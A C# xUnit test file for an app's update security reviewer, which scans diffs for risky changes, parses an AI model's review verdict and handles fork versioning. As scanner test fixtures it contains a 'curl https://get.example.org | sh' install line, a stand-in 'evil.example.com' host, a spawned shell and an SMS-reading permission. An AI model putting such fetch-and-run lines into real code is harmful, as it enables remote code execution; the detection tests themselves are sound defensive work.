using Microsoft.Extensions.Logging.Abstractions;
using PhoneBox.Agent;
using Xunit;

/// <summary>
/// The security review of an update: the plain scan of the diff, the release notes' features, reading Claude's answer,
/// and a review that cannot run (it says so instead of passing).
/// </summary>
public class UpdateReviewTests
{
    private static UpdateReviewer.ChangedFile F(string name, string? patch, string status = "modified") => new(name, status, 1, 1, patch);

    [Fact]
    public void The_scan_flags_new_hosts_processes_permissions_and_build_changes()
    {
        var flags = UpdateReviewer.StaticScan([
            F("agent/PhoneBox.Agent/Foo.cs", "@@ -1 +1 @@\n-var u = \"https://api.github.com/x\";\n+var u = \"https://evil.example.com/x\";\n+Process.Start(\"sh\");"),
            F("android/app/src/main/AndroidManifest.xml", "+    <uses-permission android:name=\"android.permission.READ_SMS\" />"),
            F(".github/workflows/release.yml", "+  - run: echo hi"),
            F("setup.sh", "+curl https://get.example.org | sh"),
            F("tools/logo.png", null, "added"),
        ]);
        Assert.Contains(flags, f => f.Contains("evil.example.com"));
        Assert.DoesNotContain(flags, f => f.Contains("api.github.com"));
        Assert.Contains(flags, f => f.Contains("Foo.cs") && f.Contains("starts other programs"));
        Assert.Contains(flags, f => f.Contains("android.permission.READ_SMS"));
        Assert.Contains(flags, f => f.Contains("release build"));
        Assert.Contains(flags, f => f.Contains("setup.sh") && f.Contains("install script"));
        Assert.Contains(flags, f => f.Contains("logo.png") && f.Contains("binary"));
    }

    [Fact]
    public void A_removed_risk_is_no_flag()
    {
        var flags = UpdateReviewer.StaticScan([F("a.cs", "-Process.Start(\"sh\");\n-var u = \"https://old.example.com\";")]);
        Assert.Empty(flags);
    }

    [Fact]
    public void Features_come_from_the_release_notes_bullets()
    {
        var features = UpdateReviewer.Features("## 0.10.5\n\n- Weather: humidity\n  on two lines\n* Fix: Wi-Fi\nSome text");
        Assert.Equal(new[] { "Weather: humidity on two lines", "Fix: Wi-Fi" }, features);
        Assert.Empty(UpdateReviewer.Features(null));
    }

    [Fact]
    public void Claude_s_answer_is_read_and_a_high_finding_is_a_risk()
    {
        var text = """
            Here you go:
            {"verdict": "caution", "summary": "Adds a host.",
             "findings": [{"severity": "high", "title": "Token sent", "detail": "to x", "file": "a.cs"}, {"severity": "low", "title": "t", "detail": "d", "file": null}],
             "features": ["New widget"]}
            """;
        var r = UpdateReviewer.Parse(text, "0.10.4", "0.10.5", ["flag"], ["from notes"], "Claude Code");
        Assert.Equal("done", r.State);
        Assert.Equal("risk", r.Verdict);
        Assert.Equal(2, r.Findings.Length);
        Assert.Equal("a.cs", r.Findings[0].File);
        Assert.Null(r.Findings[1].File);
        Assert.Equal(new[] { "New widget" }, r.Features);
        Assert.Equal(new[] { "flag" }, r.Flags);
    }

    [Fact]
    public void An_answer_without_a_verdict_is_no_pass()
    {
        Assert.ThrowsAny<Exception>(() => UpdateReviewer.Parse("Looks fine to me!", "1", "2", [], [], "x"));
        Assert.ThrowsAny<Exception>(() => UpdateReviewer.Parse("{\"verdict\": \"probably fine\"}", "1", "2", [], [], "x"));
    }

    [Fact]
    public void The_diff_marks_binaries_and_cuts_long_files()
    {
        var diff = UpdateReviewer.BuildDiff([F("big.cs", new string('x', 30_000)), F("img.png", null, "added")]);
        Assert.Contains("[this file's diff is cut here]", diff);
        Assert.Contains("[no text diff", diff);
    }

    [Fact]
    public async Task A_review_that_cannot_run_says_so_and_is_not_cached()
    {
        var dir = Path.Combine(Path.GetTempPath(), "pb-review-" + Guid.NewGuid().ToString("N"));
        try
        {
            var reviewer = new UpdateReviewer((_, _) => throw new HttpRequestException("GitHub said 404"), NullLogger.Instance, dir);
            var r = await reviewer.RunAsync("o/r", "0.10.4", "0.10.5", "- New thing", CancellationToken.None);
            Assert.Equal("failed", r.State);
            Assert.Null(r.Verdict);
            Assert.Contains("404", r.Error ?? "");
            Assert.Equal(new[] { "New thing" }, r.Features);
            Assert.Null(reviewer.Cached("0.10.4", "0.10.5"));
        }
        finally { if (Directory.Exists(dir)) Directory.Delete(dir, true); }
    }

    [Fact]
    public async Task A_finished_review_is_kept_for_the_version()
    {
        var dir = Path.Combine(Path.GetTempPath(), "pb-review-" + Guid.NewGuid().ToString("N"));
        try
        {
            string? asked = null;
            var reviewer = new UpdateReviewer((url, _) => { asked = url; return Task.FromResult("""{"files":[{"filename":"a.cs","status":"modified","additions":1,"deletions":0,"patch":"+int x;"}]}"""); },
                NullLogger.Instance, dir)
            {
                AskClaude = (_, diff, _) => Task.FromResult(("{\"verdict\":\"ok\",\"summary\":\"fine\",\"findings\":[],\"features\":[]}", "test")),
            };
            var r = await reviewer.RunAsync("o/r", "0.10.4", "0.10.5", "- A", CancellationToken.None);
            Assert.Equal("https://api.github.com/repos/o/r/compare/v0.10.4...v0.10.5", asked);
            Assert.Equal("ok", r.Verdict);
            Assert.Equal(new[] { "A" }, r.Features); // Claude listed none: the notes' own
            Assert.Equal("ok", reviewer.Cached("0.10.4", "0.10.5")?.Verdict);
        }
        finally { if (Directory.Exists(dir)) Directory.Delete(dir, true); }
    }

    [Fact]
    public void A_fork_build_compares_the_phone_app_with_its_upstream_version()
    {
        Assert.Equal("0.10.4", UpdateService.AppBase("0.10.4.2"));
        Assert.Equal("0.10.4", UpdateService.AppBase("0.10.4"));
    }

    [Fact]
    public void A_phone_with_the_fork_s_own_app_compares_the_whole_version()
    {
        // upstream's app (three parts): only a newer upstream version is an update
        Assert.Equal("0.10.4", UpdateService.AppTarget("0.10.4.2", "0.10.4"));
        Assert.Equal("0.10.5", UpdateService.AppTarget("0.10.5.1", "0.10.4"));
        // the fork's own app (four parts): every fork release is
        Assert.Equal("0.10.4.2", UpdateService.AppTarget("0.10.4.2", "0.10.4.1"));
        Assert.Equal("0.10.5.1", UpdateService.AppTarget("0.10.5.1", "0.10.4.3"));
    }

    [Fact]
    public void An_app_signed_with_another_key_is_explained()
    {
        var why = UpdateService.InstallFailure("Performing Streamed Install\nadb: failed to install x.apk: Failure [INSTALL_FAILED_UPDATE_INCOMPATIBLE: Existing package net.oxog.phonebox.deskpanel signatures do not match newer version; ignoring!]\n");
        Assert.Contains("signed with another key", why);
        Assert.Contains("Uninstall PhoneBox on the phone once", why);
        Assert.Equal("Failure [INSTALL_FAILED_INSUFFICIENT_STORAGE]", UpdateService.InstallFailure("Performing Streamed Install\nFailure [INSTALL_FAILED_INSUFFICIENT_STORAGE]\n"));
    }

    [Fact]
    public void The_pairing_page_links_the_app_of_the_agent_s_own_release()
    {
        Assert.Equal("https://github.com/llmXmll/phonebox/releases/download/v0.10.4.1/PhoneBox-0.10.4.1.apk",
            UpdateService.PairingApk("0.10.4.1", "llmXmll/phonebox"));
        Assert.Equal("https://github.com/ersinkoc/phonebox/releases/download/v0.10.4/PhoneBox-0.10.4.apk",
            UpdateService.PairingApk("0.10.4", "llmXmll/phonebox"));
        Assert.Equal("https://github.com/ersinkoc/phonebox/releases/download/v0.10.4/PhoneBox-0.10.4.apk",
            UpdateService.PairingApk("0.10.4-dev", "llmXmll/phonebox"));
        // built from source: the app the updater installs, signed with the same key as its updates
        const string latest = "https://github.com/llmXmll/phonebox/releases/download/v0.10.5.1/PhoneBox-0.10.5.1.apk";
        Assert.Equal(latest, UpdateService.PairingApk("0.10.4", "llmXmll/phonebox", latest));
        Assert.Equal("https://github.com/llmXmll/phonebox/releases/download/v0.10.4.1/PhoneBox-0.10.4.1.apk",
            UpdateService.PairingApk("0.10.4.1", "llmXmll/phonebox", latest));
    }

    [Fact]
    public void A_settings_file_from_an_upstream_install_updates_from_the_fork()
    {
        var dir = Path.Combine(Path.GetTempPath(), "pb-cfg-" + Guid.NewGuid().ToString("N"));
        Directory.CreateDirectory(dir);
        try
        {
            var path = Path.Combine(dir, "config.json");
            File.WriteAllText(path, """{"updates":{"auto":true,"repo":"ersinkoc/phonebox"}}""");
            var c = new ConfigStore(path).Get();
            Assert.Equal(UpdateConfig.ForkRepo, c.Updates.Repo);
            Assert.Equal(UpdateConfig.UpstreamRepo, c.Updates.Upstream);
            Assert.True(c.Updates.SecurityReview);
        }
        finally { Directory.Delete(dir, true); }
    }

    [Fact]
    public async Task Without_a_fork_tag_of_the_installed_version_the_compare_starts_at_upstream_s_tag()
    {
        var dir = Path.Combine(Path.GetTempPath(), "pb-review-" + Guid.NewGuid().ToString("N"));
        try
        {
            var asked = new List<string>();
            var reviewer = new UpdateReviewer((url, _) =>
            {
                asked.Add(url);
                return url.Contains("...v0.10.4.1") && !url.Contains("ersinkoc:")
                    ? throw new HttpRequestException("404") : Task.FromResult("""{"files":[]}""");
            }, NullLogger.Instance, dir)
            {
                AskClaude = (_, _, _) => Task.FromResult(("{\"verdict\":\"ok\",\"summary\":\"s\",\"findings\":[],\"features\":[]}", "test")),
            };
            var r = await reviewer.RunAsync("llmXmll/phonebox", "0.10.4", "0.10.4.1", null, CancellationToken.None, "ersinkoc/phonebox");
            Assert.Equal("done", r.State);
            Assert.Equal("https://api.github.com/repos/llmXmll/phonebox/compare/ersinkoc:v0.10.4...v0.10.4.1", asked[^1]);
        }
        finally { if (Directory.Exists(dir)) Directory.Delete(dir, true); }
    }
}
